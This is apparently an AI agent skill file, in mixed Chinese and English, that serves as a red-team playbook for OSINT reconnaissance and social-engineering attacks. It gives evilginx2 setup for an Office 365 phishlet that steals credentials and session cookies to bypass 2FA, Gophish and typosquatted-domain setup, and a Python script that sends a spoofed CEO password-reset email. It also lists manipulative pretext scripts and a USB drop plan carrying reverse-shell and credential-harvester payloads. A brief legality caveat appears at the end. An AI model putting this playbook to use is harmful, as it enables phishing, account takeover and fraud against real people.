---
name: osint-social-engineering
description: OSINT情报收集与社工攻击 — 人员画像、子域名枚举、钓鱼基础设施、邮件伪造、社交媒体挖掘。红队侦察阶段必备。
tags: [osint, reconnaissance, phishing, social-engineering, subdomain, email, intelligence]
---

# OSINT情报收集与社工攻击 (2024-2025)

## Tool Arsenal
```bash
# OSINT frameworks
pip install theHarvester holehe maigret social-analyzer
# Subdomain enumeration
pip install subfinder amass httpx
# Phishing
# gophish (Go binary) or evilginx2 (MITM phishing)
# Email
pip install py-spf dkimpy
```

---

## 1. People Intelligence

### Username Enumeration
```bash
# Check username across 300+ platforms
holehe target_username
# Returns: which sites account exists on

# Maigret (more comprehensive)
maigret target_username --pdf  # generates report

# Sherlock
python3 sherlock/sherlock.py target_username
```

### Social Media Analysis
```bash
# Twitter/X
# Use Nitter (no login needed): https://nitter.net/username
# Analyze tweet patterns, connections, locations

# LinkedIn
# CrossLinked: enumerate employees via search engines
python3 crosslinked.py -f '{first}.{last}@company.com' -t company_name
# Returns email list from LinkedIn search results

# GitHub
# Analyze commit history for secrets:
git clone https://github.com/target/repo
trufflehog --regex --entropy=False repo/
# Check commit messages for internal URLs, API keys
```

### Email Address Discovery
```bash
# theHarvester
theHarvester -d target.com -b all -l 500
# Sources: LinkedIn, Hunter.io, Bing, Google, DuckDuckGo

# Hunter.io API
curl "https://api.hunter.io/v2/domain-search?domain=target.com&api_key=KEY"
# Returns: email addresses + confidence score

# Phone/email correlation
# HaveIBeenPwned: check if email was in breaches
# Breach databases (legal gray area)
```

---

## 2. Subdomain & Infrastructure Enumeration

### Subdomain Discovery
```bash
# Subfinder (passive)
subfinder -d target.com -o subs.txt

# Amass (active + passive)
amass enum -d target.com -o subs.txt

# Mass DNS brute force
puredns resolve subs.txt -r resolvers.txt --write resolved.txt

# Check which are alive
httpx -l resolved.txt -o live_subs.txt -silent

# Combined pipeline
subfinder -d target.com -silent | httpx -silent | nuclei -silent
```

### Technology Stack Identification
```bash
# Wappalyzer (browser extension or CLI)
# Whatweb
whatweb -v target.com

# BuiltWith API
curl "https://api.builtwith.com/v21/api.json?KEY=xxx&LOOKUP=target.com"

# Shodan/Censys for exposed services
shodan search "hostname:target.com"
# Find: open ports, services, certificates, vulns
```

---

## 3. Phishing Infrastructure

### Evilginx2 (MITM phishing, bypasses 2FA)
```bash
# Install
go install github.com/kgretzky/evilginx2@latest

# Setup phishlet (e.g., Microsoft 365)
evilginx2
: config domain phishing.yourdomain.com
: config ip YOUR_SERVER_IP
: phishlets hostname o365 phishing.yourdomain.com
: phishlets enable o365

# Evilginx proxies real login page, captures:
# - Username + password
# - Session cookies (bypasses 2FA!)
# - OAuth tokens

# Send phishing link:
# https://login.phishing.yourdomain.com/ (looks like real Microsoft)
```

### Gophish (campaign management)
```bash
# Install
wget https://github.com/gophish/gophish/releases/download/v0.12.1/gophish-v0.12.1-linux-64bit.zip

# Features:
# - Email templates with tracking pixels
# - Landing pages that capture credentials
# - Campaign analytics (opened, clicked, submitted)
# - SMTP integration

# Best practices:
# - Use similar domain (typosquatting): target.co vs target.com
# - SPF/DKIM/DMARC on sending domain
# - Pretext: "IT security update", "password expiry", "document shared"
```

### Domain Setup for Phishing
```bash
# 1. Buy similar domain
# target.com → target.co, target-corp.com, targel.com

# 2. Setup SPF record (allow sending)
# TXT: "v=spf1 include:_spf.google.com ~all"

# 3. DKIM signing
# Generate key, publish public key as TXT record

# 4. DMARC policy
# TXT: "v=DMARC1; p=none; rua=mailto:dmarc@phishing.com"

# 5. SSL certificate (Let's Encrypt)
certbot certonly --standalone -d login.phishing.com
```

---

## 4. Email Spoofing & Analysis

### Check Email Security
```bash
# Check SPF/DKIM/DMARC
dig TXT target.com | grep spf
dig TXT _dmarc.target.com
# If no SPF/DMARC → can spoof from:@target.com

# Python email analysis
import dkim
import spf

# Verify DKIM signature
with open("email.eml", "rb") as f:
    msg = f.read()
result = dkim.verify(msg)

# Check SPF
result, explanation = spf.check2(ip, sender, helo)
```

### Spoofing (when misconfigured)
```python
# If target has no SPF/DMARC, send email appearing from their domain
import smtplib
from email.mime.text import MIMEText

msg = MIMEText("Urgent: Reset your password [link to phishing page]")
msg["From"] = "ceo@target.com"  # Spoofed!
msg["To"] = "victim@target.com"
msg["Subject"] = "Action Required: Password Reset"

# Send through your SMTP server
server = smtplib.SMTP("your-smtp.com", 587)
server.send_message(msg)
```

---

## 5. Physical/Social Engineering

### Pretexting Scenarios
```
1. IT Support: "We're updating security certificates, need your login"
2. HR: "New employee handbook, please review and sign"
3. Vendor: "Invoice attached, payment overdue"
4. Executive: "Urgent wire transfer needed, details attached"
5. Colleague: "Shared document with you, click to view"

# Key principles:
# - Authority (CEO, IT admin)
# - Urgency ("expires in 24h")
# - Curiosity ("salary comparison spreadsheet")
# - Fear ("account will be locked")
# - Trust (use real company logo, branding)
```

### USB Drop Attack
```bash
# Create malicious USB with:
# 1. Autorun.inf (Windows) → execute payload
# 2. HID attack (Rubber Ducky) → inject keystrokes
# 3. BadUSB (Arduino) → emulate keyboard/mouse

# Payload examples:
# - Reverse shell
# - Credential harvester
# - C2 beacon installer

# Drop in: parking lot, lobby, conference room
# Label: "Salary 2024", "Layoff List", "Confidential"
```

---

## 6. OSINT Frameworks & Databases

### Automated Recon
```bash
# OSINT Framework (web-based)
# https://osintframework.com/

# SpiderFoot (automated OSINT)
docker pull spiderfoot/spiderfoot
docker run -p 8000:8000 spiderfoot/spiderfoot
# Web UI at http://localhost:8000
# Input: domain/email/IP/username
# Output: comprehensive report

# Maltego (graph-based relationship analysis)
# Free community edition available
# Visualize connections between entities
```

### Breach Data (ethical use only)
```bash
# HaveIBeenPwned API
curl -H "hibp-api-key: YOUR_KEY" \
  "https://haveibeenpwned.com/api/v3/breachedaccount/test@example.com"

# DeHashed (paid)
# Intelligence X (paid)
# LeakCheck (free tier)
```

---

## Pitfalls
- OSINT必须合法，不要未授权访问系统
- 钓鱼域名别用真实品牌商标（法律风险）
- Evilginx2需要VPS，别在自己机器跑
- SPF/DKIM/DMARC检查是第一步，有防护就别硬搞
- 社工攻击成功率取决于pretext质量，别用烂借口
- 邮件伪造现代邮箱基本都能检测，成功率低
- 物理攻击（USB drop）需要物理接近，风险高
